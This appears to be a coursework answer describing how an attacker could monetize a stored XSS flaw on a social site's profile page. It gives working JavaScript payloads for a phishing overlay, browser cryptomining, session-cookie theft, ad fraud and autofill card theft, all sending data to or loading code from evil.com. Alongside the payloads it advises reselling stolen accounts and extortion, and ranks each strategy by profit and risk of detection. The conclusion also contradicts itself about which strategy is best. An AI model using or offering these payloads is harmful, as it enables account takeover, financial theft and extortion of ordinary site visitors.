# Question B: Monetizing the Vulnerability

## Overview

Eve can monetize her ability to inject arbitrary HTML/JavaScript into the *About Me* section of her profile by leveraging the same Stored Cross-Site Scripting (XSS) vulnerability described in Question A. Since the injected code executes in the browser of every visitor who loads her profile page — in the trusted origin of `friendly.com` — Eve can exploit the visitor's trust, browser context, and active session to generate revenue. Below are several monetization strategies, ranked by practicality and potential income.

---

## Strategy 1: Credential Phishing (Highest Value)

### Mechanism

Eve injects a JavaScript-based phishing overlay that mimics `friendly.com`'s login or password-change page:

```html
<script>
  // Create an overlay that looks like a login form
  var overlay = document.createElement('div');
  overlay.innerHTML = `
    <div style="position:fixed;top:0;left:0;width:100%;height:100%;
                background:rgba(0,0,0,0.7);z-index:999999;">
      <form id="phish-form" style="background:white;padding:40px;
                margin:10% auto;border-radius:8px;">
        <h2>Please log in again</h2>
        <input type="text" name="username" placeholder="Username" required>
        <input type="password" name="password" placeholder="Password" required>
        <button type="submit">Log In</button>
      </form>
    </div>
  `;
  document.body.appendChild(overlay);

  // Exfiltrate credentials to Eve's server
  overlay.querySelector('#phish-form').addEventListener('submit', function(e) {
    e.preventDefault();
    var data = new FormData(this);
    fetch('https://evil.com/phish', {
      method: 'POST',
      body: data,
      mode: 'no-cors'
    });
    // Optionally show a fake success message and remove the overlay
    overlay.remove();
  });
</script>
```

### Revenue Model

1. Eve collects username–password pairs from every visitor who interacts with the fake login prompt.
2. She sells the harvested credentials on dark web marketplaces or through broker networks. Compromised social media accounts have established demand, particularly accounts with large followings or verified status.
3. Alternatively, Eve can directly use the credentials to:
   - Sell access to high-value accounts (followers, influence).
   - Launch further attacks from those accounts (as described in Strategy 3).

### Why This Works

- The overlay mimics a legitimate "re-authentication" prompt, which social networks commonly request during sensitive actions.
- The script runs in the `friendly.com` context, so the overlay can be styled identically to the real site, making it indistinguishable to most users.
- The attack requires no server-side change — only client-side HTML injection, which Eve already controls.

---

## Strategy 2: Cryptocurrency Mining (Passive, Continuous Income)

### Mechanism

Eve injects a JavaScript-based cryptomining script (e.g., a CoinHive-like library or a more modern equivalent) into her About Me section:

```html
<script src="https://evil.com/miner.js"></script>
<script>
  // Start mining Monero or another cryptocurrency
  var miner = new CoinHive('YOUR_SITE_KEY', 'Visitor');
  miner.start();
</script>
```

### Revenue Model

- Each visitor's browser allocates CPU cycles to mine cryptocurrency for Eve's mining pool address.
- Income is proportional to the number and duration of visitors, and the computational power of their devices.
- For a popular profile or if Eve promotes her profile, this can generate steady passive income.

### Why This Works

- The script executes in the browser context automatically when the page loads.
- Mining happens invisibly in the background; visitors notice only a slight performance degradation, which is unlikely to be traced back to a single profile's About Me field.
- No user interaction is required.

### Limitations

- Modern browsers and extensions (e.g., CoinBlockerList) detect and block most cryptomining scripts.
- Browsers may throttle or throttle background tabs, reducing effective hashrate.

---

## Strategy 3: Session Hijacking and Account Takeover

### Mechanism

If `friendly.com` does not use `HttpOnly` flags on its session cookies, the injected JavaScript can read the visitor's session cookie:

```html
<script>
  // Steal the session cookie
  var cookie = document.cookie; // e.g., "sessionid=abc123; ...";
  // Send it to Eve's server
  new Image().src = 'https://evil.com/steal?cookie=' + encodeURIComponent(cookie);
</script>
```

### Revenue Model

1. Eve captures the full session cookie of each visitor.
2. She replays this cookie to impersonate the victim on `friendly.com`, gaining full access to their account.
3. She can monetize compromised accounts by:
   - **Selling account access** on underground markets (prices range from a few dollars for ordinary accounts to hundreds for accounts with many followers or premium subscriptions).
   - **Extorting the account owner** by threatening to leak private messages, photos, or personal data.
   - **Using the compromised account** to launch further phishing campaigns (Strategy 1) against the victim's contacts, exponentially increasing the attacker's reach.

### Why This Works

- The XSS script runs in the `friendly.com` origin and has unrestricted access to `document.cookie` unless the `HttpOnly` flag is set.
- HTTP cookies are automatically sent with every request to the domain, so replaying a stolen cookie is trivial (e.g., via browser DevTools or a curl command).

### Prerequisite

This strategy requires that the session cookie lacks the `HttpOnly` attribute — a common misconfiguration in poorly secured applications.

---

## Strategy 4: Ad Fraud and Click Injection

### Mechanism

Eve injects hidden or disguised advertisement elements that generate revenue through an ad network she controls or has compromised:

```html
<!-- Hidden ad that generates revenue per impression -->
<img src="https://evil.com/ad?campaign=12345" style="display:none;" alt="">

<!-- Fake ad buttons that generate revenue per click -->
<div style="position:absolute;z-index:1;top:0;left:0;width:100%;height:100%;">
  <a href="https://evil.com/ad-click?campaign=12345" 
     style="position:absolute;top:10px;left:10px;">
    Click here for free stuff!
  </a>
</div>
```

### Revenue Model

- **CPM (Cost Per Mille)**: Eve earns a small amount (typically $0.50–$5.00 per 1,000 impressions) for each visitor who loads her profile.
- **CPC (Cost Per Click)**: Eve earns more per visitor who clicks a disguised ad element.

### Why This Works

- Ad networks pay for impressions and clicks regardless of whether the traffic is human or artificial.
- The hidden image approach generates impression revenue passively.
- Disguised clickable elements can generate click revenue, though they risk user complaints and ad network fraud detection.

### Limitations

- Revenue per visitor is very low for CPM models.
- Ad networks employ fraud detection that may detect and block suspicious traffic patterns.

---

## Strategy 5: Banking / Payment Information Theft

### Mechanism

If a victim happens to be logged into their bank or payment service in the same browser session (session reuse), Eve can inject a form that leverages the browser's autofill capability to harvest saved financial data:

```html
<form id="bank-form" action="https://evil.com/steal" method="POST" style="display:none;">
  <input name="card-number" autocomplete="cc-number">
  <input name="card-exp" autocomplete="cc-exp">
  <input name="card-cvc" autocomplete="cc-csc">
</form>
<script>
  // If the browser autofills, exfiltrate the data
  document.getElementById('bank-form').onsubmit = function() {
    fetch('https://evil.com/steal', {
      method: 'POST',
      body: new FormData(this),
      mode: 'no-cors'
    });
  };
  // Trigger a submit-like event or simply steal existing autofill values
  var inputs = document.querySelectorAll('input[autocomplete]');
  inputs.forEach(function(input) {
    if (input.value) {
      fetch('https://evil.com/steal?data=' + encodeURIComponent(input.value));
    }
  });
</script>
```

### Revenue Model

- Direct theft of payment credentials for unauthorized purchases.
- Selling stolen financial data on dark web markets at premium prices.

### Why This Works

- Modern browsers auto-fill saved payment information into forms with appropriate `autocomplete` attributes.
- If a user has saved payment data and visits Eve's profile, the browser may populate the fields, which Eve's script then exfiltrates.

---

## Comparative Summary

| Strategy | Effort | Revenue Potential | Risk of Detection |
|---|---|---|---|
| Credential Phishing | Low | High (per account) | Medium |
| Cryptomining | Very Low | Moderate (passive) | Low |
| Session Hijacking | Very Low | High (per account) | Low |
| Ad Fraud | Very Low | Low (per impression) | Low |
| Payment Theft | Low | Very High (per victim) | High |

## Conclusion

Eve has multiple monetization paths available to her, all stemming from a single stored XSS vulnerability. The most lucrative near-term strategy is **credential phishing** (Strategy 1), which provides high-value stolen accounts with minimal effort and a reasonable degree of stealth. For continuous passive income, **cryptocurrency mining** (Strategy 2) and **ad fraud** (Strategy 4) are viable but yield lower per-visitor returns. The highest-value target is **session hijacking** (Strategy 3), which, if the session cookie is not protected by `HttpOnly`, provides Eve with full account takeover capability at near-zero cost.
